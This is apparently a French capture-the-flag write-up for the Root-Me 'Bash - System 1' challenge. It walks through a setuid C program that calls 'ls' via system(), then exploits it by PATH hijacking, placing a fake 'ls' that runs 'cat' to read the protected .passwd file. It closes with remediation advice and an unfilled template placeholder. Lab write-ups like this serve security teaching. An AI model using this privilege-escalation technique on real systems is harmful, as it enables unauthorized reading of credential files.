# [Root-Me] App - Script — Bash - System 1

---

## 1. Analyse du code / comportement

```c
    #include <stdlib.h>
    #include <sys/types.h>
    #include <unistd.h>
     
    int main(void)
    {
        setreuid(geteuid(), geteuid());
        system("ls /challenge/app-script/ch11/.passwd");
        return 0;
    }

```

Point clé :
- `Le script fait un appel à 'ls' grâce à system()`
- **Vulnérabilité identifiée :** `PATH hijacking, le programme appelle ls grâce au PATH, en modifiant ce dernier, il est aisé de remplacer 'ls' par notre propre version.`

---

## 3. Exploitation

```bash
app-script-ch11@challenge02:~$ cat /tmp/temp/ls
#!/bin/bash

cat $1
app-script-ch11@challenge02:/tmp/temp$ export PATH=/tmp/temp:$PATH
app-script-ch11@challenge02:/tmp/temp$ cd ~
app-script-ch11@challenge02:~$ ./ch11 
***********
```


Résultat :
- Exécution avec les privilèges de `cat /challenge/app-script/ch11/.passwd` et lecture de `.passwd`.

---

## 4. Solution

Utiliser execve() à la place de system() qui est plus sécurisé. Pour éviter cette situation en particulier il aurait fallu utiliser /bin/ls à la place de ls.

## 5. Remédiation

- `[Correction concrète : chemin absolu, execve(), suppression des privilèges inutiles, validation des entrées, etc.]`
